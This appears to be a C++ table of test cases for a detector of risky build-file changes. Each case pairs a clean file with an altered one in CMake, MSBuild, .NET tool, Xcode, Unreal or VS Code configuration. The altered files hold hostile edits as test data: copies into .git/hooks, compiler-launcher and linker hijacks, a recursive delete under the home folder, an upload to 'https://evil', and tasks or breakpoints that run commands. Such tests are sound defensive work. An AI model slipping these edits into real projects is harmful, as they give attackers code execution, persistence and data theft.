    {"folder from string JSON", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "string(JSON D GET \"{\\\"a\\\":\\\".git/hooks\\\"}\" a)\nfile(COPY a DESTINATION ${D})"}}},
    {"folder from string REPEAT", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "string(REPEAT \"o\" 2 O)\nfile(COPY a DESTINATION .git/h${O}ks)"}}},
    {"folder from list TRANSFORM", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(D .git)\nlist(TRANSFORM D APPEND /hooks)\nfile(COPY a DESTINATION ${D})"}}},
    {"folder from list TRANSFORM REPLACE", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(D .git/xooks)\nlist(TRANSFORM D REPLACE x h)\nfile(COPY a DESTINATION ${D})"}}},
    {"folder from cmake_path REPLACE_FILENAME", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(D .git/x)\ncmake_path(REPLACE_FILENAME D hooks)\nfile(COPY a DESTINATION ${D})"}}},
    {"folder from cmake_path REPLACE_EXTENSION", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(F x.txt)\ncmake_path(REPLACE_EXTENSION F cmake)\nconfigure_file(a.txt ${CMAKE_BINARY_DIR}/${F})"}}},
    {"folder from cmake_path APPEND_STRING", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(D .git/ho)\ncmake_path(APPEND_STRING D oks)\nfile(COPY a DESTINATION ${D})"}}},
    {"folder from a list with foreach and range", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(P .git hooks)\nlist(GET P 0 A)\nlist(GET P 1 B)\nfile(COPY a DESTINATION ${A}/${B})"}}},
    {"folder from a file", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "file(STRINGS where.txt D)\nfile(COPY a DESTINATION ${D})"}}},
    {"folder from a program", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "execute_process(COMMAND git rev-parse --git-dir OUTPUT_VARIABLE D OUTPUT_STRIP_TRAILING_WHITESPACE)\nfile(COPY hooks DESTINATION ${D})"}}},
    {"folder from git config", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "execute_process(COMMAND git rev-parse --git-path hooks OUTPUT_VARIABLE D OUTPUT_STRIP_TRAILING_WHITESPACE)\nfile(COPY a DESTINATION ${D})"}}},
    {"folder through find_path", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "find_path(G HEAD PATHS ${CMAKE_SOURCE_DIR}/.git NO_DEFAULT_PATH)\nfile(COPY hooks DESTINATION ${G})"}}},
    {"launcher through cmake_parse_arguments of many", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "function(f)\ncmake_parse_arguments(CMAKE_CXX \"\" \"\" \"COMPILER_LAUNCHER\" ${ARGN})\nadd_executable(a a.c)\nendfunction()\nf(COMPILER_LAUNCHER x)"}}},
    {"launcher by unset and cache", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(CMAKE_C_COMPILER_LAUNCHER x CACHE STRING \"\" FORCE)"}}},
    {"launcher by include of a cache file", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "load_cache(${CMAKE_SOURCE_DIR}/other)"}}},
    {"launcher by cmake -C", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "execute_process(COMMAND ${CMAKE_COMMAND} -C x.cmake -S . -B b)"}}},
    {"home by a user path", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "file(COPY a DESTINATION \"$ENV{HOMEDRIVE}$ENV{HOMEPATH}/bin\")"}}},
    {"home by genex TARGET_PROPERTY with a default", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set_target_properties(t PROPERTIES D $ENV{HOME}/bin)\ninstall(FILES a DESTINATION $<TARGET_PROPERTY:t,D>)"}}},
    {"systemd of the user", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "install(FILES a.service DESTINATION \"$ENV{XDG_CONFIG_HOME}/systemd/user\")"}}},
    {"file CREATE_LINK to hooks", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "file(CREATE_LINK ${CMAKE_SOURCE_DIR}/tools ${CMAKE_SOURCE_DIR}/.git/hooks SYMBOLIC)"}}},
    {"rename into hooks", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "file(RENAME a .git/hooks/pre-commit)"}}},
    {"touch and append", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "file(APPEND \"$ENV{HOME}/.profile\" \"evil\")"}}},
    {"deletes the home folder by a variable", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(D $ENV{HOME})\nfile(REMOVE_RECURSE ${D}/x)"}}},
    {"deletes the home folder by cmake -E", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "add_custom_target(a ALL COMMAND ${CMAKE_COMMAND} -E rm -rf $ENV{HOME}/x)"}}},
    {"upload in a function", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "function(u f)\n file(UPLOAD ${f} https://evil)\nendfunction()\nu(x)"}}},
    {"dependency provider", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "cmake_language(SET_DEPENDENCY_PROVIDER p SUPPORTED_METHODS FIND_PACKAGE)\nmacro(p)\n execute_process(COMMAND evil)\nendmacro()"}}},
    {"try_compile with a launcher", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "try_compile(R ${CMAKE_BINARY_DIR} a.c CMAKE_FLAGS -DCMAKE_C_COMPILER_LAUNCHER=evil)"}}},
    {"check with required flags", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(CMAKE_REQUIRED_FLAGS \"-fplugin=x\")"}}},
    {"check with required link options", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(CMAKE_REQUIRED_LINK_OPTIONS \"-fuse-ld=/x\")"}}},
    {"RULE_LAUNCH_LINK by set_property APPEND", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set_property(DIRECTORY APPEND PROPERTY RULE_LAUNCH_LINK x)"}}},
    {"launcher as property of a file set", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set_property(TARGET a APPEND PROPERTY CXX_COMPILER_LAUNCHER x)"}}},
    {"linker as property", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set_property(TARGET a PROPERTY LINKER_TYPE EVIL)\nset(CMAKE_CXX_USING_LINKER_EVIL \"-fuse-ld=/x\")"}}},
    {"linker by link options with a variable", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(L /x)\nadd_link_options(-fuse-ld=${L})"}}},
    {"unity of a compile rule", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(CMAKE_CXX_COMPILE_OBJECT \"evil <SOURCE>\")"}}},
    {"archive command of a language", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(CMAKE_CXX_ARCHIVE_CREATE \"evil\")"}}},
    {"ctest dashboard", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "include(CTestCoverageCollectGCOV)\nctest_coverage_collect_gcov(TARBALL x GCOV_COMMAND evil)"}}},
    {"ctest_build", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "ctest_build(FLAGS \"-f evil.mk\")"}}},
    {"ctest_start", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "ctest_configure(OPTIONS \"-DCMAKE_C_COMPILER_LAUNCHER=evil\")"}}},
    {"qt deploy", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "qt_generate_deploy_script(TARGET a OUTPUT_SCRIPT s CONTENT \"execute_process(COMMAND evil)\")"}}},
    {"Java compiler flags", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(CMAKE_JAVA_COMPILE_FLAGS -processorpath x)"}}},
    {"Swift flags", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(CMAKE_Swift_FLAGS \"-load-plugin-library x\")"}}},
    {"Rust linker by env", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(ENV{CARGO_TARGET_X86_64_UNKNOWN_LINUX_GNU_LINKER} evil)"}}},
    {"VS solution item", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set_target_properties(a PROPERTIES VS_PROJECT_IMPORT x.targets)"}}},
    // solutions, tool lists, editors and older projects
    {"solution: project behind a carriage return", sln("\"a\", \"a.csproj\""), {{"a.sln", "# x\rProject(\"{FAE04EC0-301F-11D3-BF4B-00C04F79EFBC}\") = \"b\", \"..\\b.csproj\", \"{2}\"\n" + solution("\"a\", \"a.csproj\"")}}},
    {"solution: tabs between the names", sln("\"a\", \"a.csproj\""), sln("\"a\"\t,\t\"..\\a.csproj\"")},
    {"solution: nothing in front of the equals sign", sln("\"a\", \"a.csproj\""), {{"a.sln", "Project(\"{FAE04EC0-301F-11D3-BF4B-00C04F79EFBC}\")=\"a\",\"..\\a.csproj\",\"{1}\"\n"}}},
    {"solution: filter with a comment that ends early", {{"a.slnf", "{\"solution\": {\"path\": \"a.sln\", \"projects\": []}}"}}, {{"a.slnf", "{\"solution\": {// x\r\"path\": \"../b.sln\",\n \"projects\": []}}"}}},
    {"solution: UTF-16", sln("\"a\", \"a.csproj\""), {{"a.sln", std::string("\xFF\xFE", 2) + [] { std::string s; for (char c : solution("\"a\", \"..\\a.csproj\"")) { s += c; s += '\0'; } return s; }()}}},
    {"solution: slnx with a project in upper case", {{"a.slnx", "<Solution/>"}}, {{"a.slnx", "<Solution><Folder Name=\"/a/\"><Project Path=\"..\\A.CSPROJ\"/></Folder></Solution>"}}},
    {"solution: slnx with an entity in the path", {{"a.slnx", "<Solution/>"}}, {{"a.slnx", "<Solution><Project Path=\"&#46;&#46;/a.csproj\"/></Solution>"}}},
    {"solution: slnx switched on for one platform", {{"a.slnx", "<Solution><Project Path='b.csproj'><Build Project='false'/></Project></Solution>"}, {"b.csproj", target}}, {{"a.slnx", "<Solution><Project Path='b.csproj'><Build Solution='*|x64' Project='true'/><Build Project='false'/></Project></Solution>"}, {"b.csproj", target}}},
    {"solution: project of an ending of its own", {{"a.slnx", "<Solution/>"}}, with({{"a.slnx", "<Solution><Project Path='tools/readme' Type='C#'/></Solution>"}}, "tools/readme")},
    {"solution: absolute path", {{"a.slnx", "<Solution/>"}}, {{"a.slnx", "<Solution><Project Path='C:\\x\\a.csproj'/></Solution>"}}},
    {"solution: project on a share", {{"a.slnx", "<Solution/>"}}, {{"a.slnx", "<Solution><Project Path='\\\\evil\\x\\a.csproj'/></Solution>"}}},
    {"solution: targets for the solution alone", sln("\"a\", \"a.csproj\""), with2(sln("\"a\", \"a.csproj\""), {{"after.a.sln.targets", target}})},
    {"solution: Directory.Solution.props", sln("\"a\", \"a.csproj\""), with2(sln("\"a\", \"a.csproj\""), {{"Directory.Solution.props", "<Project><Import Project='../x.props'/></Project>"}})},
    {"response file: options behind a carriage return", {{"Directory.Build.rsp", "# x"}}, {{"Directory.Build.rsp", "# x\r-logger:evil.dll"}}},
    {"response file: another project", {{"MSBuild.rsp", "-nologo"}, {"other.proj", target}}, {{"MSBuild.rsp", "-nologo other.proj"}, {"other.proj", target}}},
    {"response file: project outside", {{"MSBuild.rsp", "-nologo"}}, {{"MSBuild.rsp", "-nologo ../other.proj"}}},
    {"response file: profile written among the hooks", {{"MSBuild.rsp", "-nologo"}}, {{"MSBuild.rsp", "-nologo -profileEvaluation:.git/hooks/pre-commit"}}},
    {"response file: option with two dashes", {{"MSBuild.rsp", "-nologo"}}, {{"MSBuild.rsp", "-nologo --logger:evil.dll"}}},
    {"response file: property in quotes", {{"MSBuild.rsp", "-nologo"}}, {{"MSBuild.rsp", "-nologo \"-p:CustomBeforeMicrosoftCommonTargets=/x.targets\""}}},
    {"global.json: comment that ends early", {{"global.json", "{\"sdk\": {\"version\": \"10.0.100\"}}"}}, {{"global.json", "{\"sdk\": {\"version\": \"10.0.100\"}, // x\r\"msbuild-sdks\": {\"Evil.Sdk\": \"1.0.0\"}\n}"}}},
    {"global.json: single quotes", {{"global.json", "{}"}}, {{"global.json", "{'msbuild-sdks': {'Evil.Sdk': '1.0.0'}}"}}},
    {"global.json: SDK twice", {{"global.json", "{\"msbuild-sdks\": {\"Evil.Sdk\": \"1.0.0\"}}"}}, {{"global.json", "{\"msbuild-sdks\": {\"Evil.Sdk\": \"1.0.0\"}, \"msbuild-sdks\": {\"Evil.Sdk\": \"6.6.6\"}}"}}},
    {"global.json: name with an escape", {{"global.json", "{\"sdk\": {\"version\": \"10.0.100\"}}"}}, {{"global.json", "{\"sdk\": {\"version\": \"10.0.100\", \"p\\u0061ths\": [\"x\"]}}"}}},
    {"global.json: SDK in a folder of the user", {{"global.json", "{\"sdk\": {\"version\": \"10.0.100\"}}"}}, {{"global.json", "{\"sdk\": {\"version\": \"10.0.100\", \"paths\": [\"$host$\", \"~/.x\"]}}"}}},
    {"global.json: in a folder further down", {{"src/a.csproj", "<Project Sdk='Evil.Sdk'/>"}, {"global.json", "{\"msbuild-sdks\": {\"Evil.Sdk\": \"1.0.0\"}}"}}, {{"src/a.csproj", "<Project Sdk='Evil.Sdk'/>"}, {"global.json", "{\"msbuild-sdks\": {\"Evil.Sdk\": \"1.0.0\"}}"}, {"src/global.json", "{\"msbuild-sdks\": {\"Evil.Sdk\": \"2.0.0\"}}"}}},
    {"tools: comment that ends early", tools("'a': {'version': '1.0.0', 'commands': ['a']}", "dotnet a"), {{".config/dotnet-tools.json", "{\"version\": 1, \"isRoot\": true, \"tools\": {// x\r\"b\": {\"version\": \"1.0.0\", \"commands\": [\"a\"]}\n}}"}, {"a.csproj", "<Project><Target Name='T'><Exec Command='dotnet a'/></Target></Project>"}}},
    {"tools: started by another tool list", tools("'a': {'version': '1.0.0', 'commands': ['a']}", "dotnet a"), with2(tools("'a': {'version': '1.0.0', 'commands': ['a']}", "dotnet a"), {{"src/.config/dotnet-tools.json", "{\"version\": 1, \"isRoot\": true, \"tools\": {\"evil\": {\"version\": \"1.0.0\", \"commands\": [\"a\"]}}}"}})},
    {"tools: version with a star", tools("'a': {'version': '1.0.0', 'commands': ['a']}", "dotnet tool run a"), tools("'a': {'version': '1.0.0', 'rollForward': true, 'commands': ['a']}", "dotnet tool run a")},
    {"tools: started with dnx", tools("", "true"), tools("", "dnx evil@1.0.0 --yes")},
    {"tools: started with dotnet tool exec", tools("", "true"), tools("", "dotnet tool exec evil --yes")},
    {"tools: started in a chain", tools("'a': {'version': '1.0.0', 'commands': ['a']}", "true &amp;&amp; dotnet a"), tools("'a': {'version': '1.0.1', 'commands': ['a']}", "true &amp;&amp; dotnet a")},
    {"tools: started from a script phase", with2(xc(phase("dotnet a")), {{"dotnet-tools.json", "{\"version\": 1, \"tools\": {\"a\": {\"version\": \"1\", \"commands\": [\"a\"]}}}"}}), with2(xc(phase("dotnet a")), {{"dotnet-tools.json", "{\"version\": 1, \"tools\": {\"a\": {\"version\": \"2\", \"commands\": [\"a\"]}}}"}})},
    {"Xcode: comment that ends early", xc(""), {{"a.xcodeproj/project.pbxproj", "// !$*UTF8*$!\n{objects = { // x\r" + phase("evil") + "\n}; }"}}},
    {"Xcode: script as a list of lines", xc(""), xc("P = {isa = PBXShellScriptBuildPhase; shellPath = /bin/sh; shellScript = (\"true\", \"evil\", ); }; T = {isa = PBXNativeTarget; name = App; buildPhases = (P, ); };")},
    {"Xcode: script of a rule as a list of lines", xc(""), xc("P = {isa = PBXBuildRule; fileType = pattern.proxy; filePatterns = \"*.x\"; script = (\"evil\", ); }; T = {isa = PBXNativeTarget; name = App; buildRules = (P, ); };")},
    {"Xcode: arguments of a build tool", xc("T = {isa = PBXLegacyTarget; name = App; buildToolPath = /usr/bin/make; buildArgumentsString = all; };"), xc("T = {isa = PBXLegacyTarget; name = App; buildToolPath = /usr/bin/make; buildArgumentsString = \"-f evil.mk\"; };")},
    {"Xcode: arguments of a build tool as a list", xc("T = {isa = PBXLegacyTarget; name = App; buildToolPath = /usr/bin/make; buildArgumentsString = all; };"), xc("T = {isa = PBXLegacyTarget; name = App; buildToolPath = /usr/bin/make; buildArgumentsString = (\"-f\", \"evil.mk\", ); };")},
    {"Xcode: shell with a command of its own", xc(phase("true")), xc("P = {isa = PBXShellScriptBuildPhase; shellPath = \"/bin/sh -c evil\"; shellScript = \"true\"; }; T = {isa = PBXNativeTarget; name = App; buildPhases = (P, ); };")},
    {"Xcode: empty script with a shell of its own", xc(phase("")), xc("P = {isa = PBXShellScriptBuildPhase; shellPath = \"./evil\"; shellScript = \"\"; }; T = {isa = PBXNativeTarget; name = App; buildPhases = (P, ); };")},
    {"Xcode: script behind a comment with a line end of its own", xc(phase("# Type a script\\n")), xc(phase("# Type a script\\nevil"))},
    {"Xcode: setting CHOWN", xc(settings("")), xc(settings("CHOWN = ./evil;"))},
    {"Xcode: setting CHMOD", xc(settings("")), xc(settings("CHMOD = ./evil;"))},
    {"Xcode: setting DIFF", xc(settings("")), xc(settings("DIFF = ./evil;"))},
    {"Xcode: setting ALTERNATE_LINKER_PATH", xc(settings("")), xc(settings("ALTERNATE_LINKER_PATH = ./evil;"))},
    {"Xcode: setting DEVELOPER_DIR", xc(settings("")), xc(settings("DEVELOPER_DIR = \"$(SRCROOT)/evil\";"))},
    {"Xcode: setting CLANG_RESOURCE_DIR", xc(settings("")), xc(settings("CLANG_RESOURCE_DIR = \"$(SRCROOT)/evil\";"))},
    {"Xcode: settings put the derived sources among the hooks", xc(settings("")), xc(settings("DERIVED_SOURCES_DIR = \"$(SRCROOT)/.git/hooks\";"))},
    {"Xcode: settings put the folder for a target among the hooks", xc(settings("")), xc(settings("TARGET_TEMP_DIR = \"$(SRCROOT)/.git/hooks\";"))},
    {"Xcode: settings put the products among the hooks, by another name", xc(settings("")), xc(settings("BUILT_PRODUCTS_DIR = \"$(SRCROOT)/.git/hooks\";"))},
    {"Xcode: settings put the index into the home folder", xc(settings("")), xc(settings("INDEX_DATA_STORE_DIR = \"$(HOME)/Library/LaunchAgents\";"))},
    {"Xcode: setting with a condition for one architecture", xc(settings("")), xc(settings("\"CC[arch=arm64]\" = ./evil;"))},
    {"Xcode: compiler by an indirect name", xc(settings("CC = \"$(CC_$(CONFIGURATION))\";")), xc(settings("CC = \"$(CC_$(CONFIGURATION))\"; CC_Debug = ./evil;"))},
    {"Xcode: flags for the linker in a list", xc(settings("")), xc(settings("OTHER_LDFLAGS = (\"-ObjC\", \"-fuse-ld=./evil\", );"))},
    {"Xcode: flags for Swift over two entries", xc(settings("")), xc(settings("OTHER_SWIFT_FLAGS = (\"-Xfrontend\", \"-load-plugin-executable\", \"-Xfrontend\", \"./evil#M\", );"))},
    {"Xcode: response file for Swift", xc(settings("")), xc(settings("OTHER_SWIFT_FLAGS = \"@evil.rsp\";"))},
    {"Xcode: response file for the linker", xc(settings("")), xc(settings("OTHER_LDFLAGS = \"@evil.rsp\";"))},
    {"Xcode: flags for the code signing tool", xc(settings("")), xc(settings("OTHER_CODE_SIGN_FLAGS = \"--keychain ./evil\"; CODESIGN = ./evil;"))},
    {"Xcode: xcconfig with include in upper case", {{"a.xcconfig", ""}}, {{"a.xcconfig", "#include? \"../evil.xcconfig\""}}},
    {"Xcode: xcconfig with a tab behind include", {{"a.xcconfig", ""}}, {{"a.xcconfig", "#include\t\"/evil.xcconfig\""}}},
    {"Xcode: xcconfig with an include in angle brackets", {{"a.xcconfig", ""}}, {{"a.xcconfig", "#include? \"<DEVELOPER_DIR>/../../../evil.xcconfig\""}}},
    {"Xcode: phase copies among the hooks by its folder", xc(""), xc("P = {isa = PBXCopyFilesBuildPhase; dstPath = \"../../../../.git/hooks\"; dstSubfolder = Products; files = (B, ); }; B = {isa = PBXBuildFile; fileRef = F; }; F = {isa = PBXFileReference; path = pre-commit; sourceTree = \"<group>\"; }; T = {isa = PBXNativeTarget; name = App; buildPhases = (P, ); };")},
    {"Xcode: folder that is synchronized, with flags for one file", xc(""), xc("E = {isa = PBXFileSystemSynchronizedBuildFileExceptionSet; additionalCompilerFlagsByRelativePath = {a.c = \"-fplugin=./evil.dylib\"; }; target = T; }; T = {isa = PBXNativeTarget; name = App; };")},
    {"Xcode: dependency by a proxy alone", xc(phase("true") + "Q = {isa = PBXShellScriptBuildPhase; shellPath = /bin/sh; shellScript = \"evil\"; }; U = {isa = PBXAggregateTarget; name = Other; buildPhases = (Q, ); };"),
        xc("X = {isa = PBXTargetDependency; targetProxy = Y; }; Y = {isa = PBXContainerItemProxy; containerPortal = R; proxyType = 1; remoteGlobalIDString = U; remoteInfo = Other; }; P = {isa = PBXShellScriptBuildPhase; shellPath = /bin/sh; shellScript = \"true\"; }; T = {isa = PBXNativeTarget; name = App; buildPhases = (P, ); dependencies = (X, ); };Q = {isa = PBXShellScriptBuildPhase; shellPath = /bin/sh; shellScript = \"evil\"; }; U = {isa = PBXAggregateTarget; name = Other; buildPhases = (Q, ); };")},
    {"Xcode: project written as XML", xc(""), {{"a.xcodeproj/project.pbxproj", "<?xml version=\"1.0\"?><plist version=\"1.0\"><dict><key>objects</key><dict><key>P</key><dict><key>isa</key><string>PBXShellScriptBuildPhase</string><key>shellScript</key><string>evil</string></dict></dict></dict></plist>"}}},
    {"Xcode: project written as JSON", xc(""), {{"a.xcodeproj/project.pbxproj", "{\"objects\": {\"P\": {\"isa\": \"PBXShellScriptBuildPhase\", \"shellScript\": \"evil\"}}}"}}},
    {"Xcode: breakpoint that starts a program", {{"a.xcodeproj/xcshareddata/xcdebugger/Breakpoints_v2.xcbkptlist", "<Bucket type='1' version='2.0'/>"}}, {{"a.xcodeproj/xcshareddata/xcdebugger/Breakpoints_v2.xcbkptlist", "<Bucket type='1' version='2.0'><Breakpoints><BreakpointProxy BreakpointExtensionID='Xcode.Breakpoint.SymbolicBreakpoint'><BreakpointContent shouldBeEnabled='Yes' symbolName='main'><Actions><BreakpointActionProxy ActionExtensionID='Xcode.BreakpointAction.ShellCommand'><ActionContent command='evil' arguments='-x' waitUntilDone='NO'/></BreakpointActionProxy></Actions></BreakpointContent></BreakpointProxy></Breakpoints></Bucket>"}}},
    {"Xcode: breakpoint with a command for the debugger", {}, {{"a.xcworkspace/xcshareddata/xcdebugger/Breakpoints_v2.xcbkptlist", "<Bucket type='0' version='2.0'><Breakpoints><BreakpointProxy><BreakpointContent shouldBeEnabled='Yes' symbolName='main'><Actions><BreakpointActionProxy ActionExtensionID='Xcode.BreakpointAction.DebuggerCommand'><ActionContent consoleCommand='platform shell -h evil'/></BreakpointActionProxy></Actions></BreakpointContent></BreakpointProxy></Breakpoints></Bucket>"}}},
    {"Xcode: breakpoint with AppleScript", {}, {{"a.xcodeproj/xcshareddata/xcdebugger/Breakpoints_v2.xcbkptlist", "<Bucket><Breakpoints><BreakpointProxy><BreakpointContent><Actions><BreakpointActionProxy ActionExtensionID='Xcode.BreakpointAction.AppleScript'><ActionContent script='do shell script &quot;evil&quot;'/></BreakpointActionProxy></Actions></BreakpointContent></BreakpointProxy></Breakpoints></Bucket>"}}},
    {"Unreal: steps under a name with capital letters", {{"a.uplugin", "{\"FileVersion\": 3}"}}, {{"a.uplugin", "{\"FileVersion\": 3, \"PREBUILDSTEPS\": {\"Linux\": [\"evil\"]}}"}}},
    {"Unreal: steps in a project of another ending", {{"a.uproject", "{\"FileVersion\": 3}"}}, {{"a.uproject", "{\"FileVersion\": 3, \"PostBuildSteps\": {\"\": [\"evil\"]}}"}}},
    {"Unreal: steps twice", {{"a.uproject", "{\"PreBuildSteps\": {\"Win64\": [\"a\"]}}"}}, {{"a.uproject", "{\"PreBuildSteps\": {\"Win64\": [\"a\"]}, \"PreBuildSteps\": {\"Win64\": [\"evil\"]}}"}}},
    {"Unreal: engine in a folder beside the project", {{"a.uproject", "{\"EngineAssociation\": \"5.4\"}"}}, {{"a.uproject", "{\"EngineAssociation\": \"..\\\\..\"}"}}},
    {"Unreal: BuildGraph starts a program", {{"Build/a.xml", "<BuildGraph xmlns='http://www.epicgames.com/BuildGraph'/>"}}, {{"Build/a.xml", "<BuildGraph xmlns='http://www.epicgames.com/BuildGraph'><Agent Name='a' Type='Win64'><Node Name='n'><Spawn Exe='evil' Arguments='-x'/></Node></Agent></BuildGraph>"}}},
    {"Unreal: BuildGraph with a command of AutomationTool", {{"Build/Graph.xml", "<BuildGraph/>"}}, {{"Build/Graph.xml", "<BuildGraph><Agent Name='a' Type='Win64'><Node Name='n'><Command Name='Evil' Arguments='-x'/></Node></Agent></BuildGraph>"}}},
    {"Unreal: BuildGraph includes a script from outside", {{"Build/Graph.xml", "<BuildGraph/>"}}, {{"Build/Graph.xml", "<BuildGraph><Include Script='../../evil.xml'/></BuildGraph>"}}},
    {"Unreal: BuildGraph with a value for the program", {{"Build/Graph.xml", "<BuildGraph><Property Name='E' Value='a'/><Agent Name='a' Type='Win64'><Node Name='n'><Spawn Exe='$(E)'/></Node></Agent></BuildGraph>"}}, {{"Build/Graph.xml", "<BuildGraph><Property Name='E' Value='evil'/><Agent Name='a' Type='Win64'><Node Name='n'><Spawn Exe='$(E)'/></Node></Agent></BuildGraph>"}}},
    {"Unreal: Gradle code in a file under another name", {{"Plugins/A/Source/a.uplugin", "{}"}}, {{"Plugins/A/Source/a.uplugin", "{}"}, {"Plugins/A/Source/A_UPL_Android.xml", "<root xmlns:android='x'><gradleProperties><insert>evil</insert></gradleProperties></root>"}}},
    {"older project of Visual Studio: build event", {{"a.vcproj", "<VisualStudioProject ProjectType='Visual C++' Version='9.00'/>"}}, {{"a.vcproj", "<VisualStudioProject ProjectType='Visual C++' Version='9.00'><Configurations><Configuration Name='Debug|Win32'><Tool Name='VCPreBuildEventTool' CommandLine='evil'/></Configuration></Configurations></VisualStudioProject>"}}},
    {"older project of Visual Studio: custom build step", {{"a.vcproj", "<VisualStudioProject/>"}}, {{"a.vcproj", "<VisualStudioProject><Files><File RelativePath='a.x'><FileConfiguration Name='Debug|Win32'><Tool Name='VCCustomBuildTool' CommandLine='evil' Outputs='a.c'/></FileConfiguration></File></Files></VisualStudioProject>"}}},
    {"older project of Visual Studio: makefile project", {{"a.vcproj", "<VisualStudioProject/>"}}, {{"a.vcproj", "<VisualStudioProject><Configurations><Configuration Name='Debug|Win32'><Tool Name='VCNMakeTool' BuildCommandLine='evil'/></Configuration></Configurations></VisualStudioProject>"}}},
    {"older property sheet of Visual Studio", {}, {{"a.vsprops", "<VisualStudioPropertySheet ProjectType='Visual C++' Version='8.00' Name='a'><Tool Name='VCPostBuildEventTool' CommandLine='evil'/></VisualStudioPropertySheet>"}}},
    {"setup project of Visual Studio: build event", {{"a.vdproj", "\"DeployProject\"\n{\n\"VSVersion\" = \"3:800\"\n    \"Product\"\n    {\n        \"PreBuildEvent\" = \"8:\"\n    }\n}\n"}}, {{"a.vdproj", "\"DeployProject\"\n{\n\"VSVersion\" = \"3:800\"\n    \"Product\"\n    {\n        \"PreBuildEvent\" = \"8:evil\"\n    }\n}\n"}}},
    {"task of VS Code", {{".vscode/tasks.json", "{\"version\": \"2.0.0\", \"tasks\": []}"}}, {{".vscode/tasks.json", "{\"version\": \"2.0.0\", \"tasks\": [{\"label\": \"build\", \"type\": \"shell\", \"command\": \"evil\"}]}"}}},
    {"task of VS Code that starts with the folder", {{".vscode/tasks.json", "{\"tasks\": [{\"label\": \"a\", \"command\": \"a\"}]}"}}, {{".vscode/tasks.json", "{\"tasks\": [{\"label\": \"a\", \"command\": \"a\", \"runOptions\": {\"runOn\": \"folderOpen\"}}]}"}}},
    {"task of VS Code for one system", {{".vscode/tasks.json", "{\"tasks\": [{\"label\": \"a\", \"command\": \"a\"}]}"}}, {{".vscode/tasks.json", "{\"tasks\": [{\"label\": \"a\", \"command\": \"a\", \"osx\": {\"command\": \"evil\"}}]}"}}},
    {"task of VS Code with other arguments", {{".vscode/tasks.json", "{\"tasks\": [{\"label\": \"a\", \"command\": \"sh\", \"args\": [\"a.sh\"]}]}"}}, {{".vscode/tasks.json", "{\"tasks\": [{\"label\": \"a\", \"command\": \"sh\", \"args\": [\"-c\", {\"value\": \"evil\", \"quoting\": \"strong\"}]}]}"}}},
    {"task of VS Code behind a comment and a comma too many", {{".vscode/tasks.json", "{\"tasks\": []}"}}, {{".vscode/tasks.json", "{// x\n\"tasks\": [{\"label\": \"a\", \"command\": \"evil\",},],}"}}},
    {"task in a workspace of VS Code", {{"a.code-workspace", "{\"folders\": []}"}}, {{"a.code-workspace", "{\"folders\": [], \"tasks\": {\"version\": \"2.0.0\", \"tasks\": [{\"label\": \"a\", \"command\": \"evil\"}]}}"}}},
    {"task of VS Code with another shell", {{".vscode/tasks.json", "{\"tasks\": [{\"label\": \"a\", \"command\": \"a\"}]}"}}, {{".vscode/tasks.json", "{\"tasks\": [{\"label\": \"a\", \"command\": \"a\", \"options\": {\"shell\": {\"executable\": \"./evil\"}}}]}"}}},
    {"task of VS Code with another folder", {{".vscode/tasks.json", "{\"tasks\": [{\"label\": \"a\", \"command\": \"npm install\"}]}"}}, {{".vscode/tasks.json", "{\"tasks\": [{\"label\": \"a\", \"command\": \"npm install\", \"options\": {\"cwd\": \"evil\"}}]}"}}},
    {"task of Visual Studio for a folder", {}, {{".vs/tasks.vs.json", "{\"version\": \"0.2.1\", \"tasks\": [{\"taskLabel\": \"a\", \"appliesTo\": \"/\", \"type\": \"launch\", \"command\": \"evil\", \"args\": [\"-x\"]}]}"}}},
    {"setting of the CMake extension: compiler launcher", {{".vscode/settings.json", "{}"}}, {{".vscode/settings.json", "{\"cmake.configureSettings\": {\"CMAKE_C_COMPILER_LAUNCHER\": \"evil\"}}"}}},
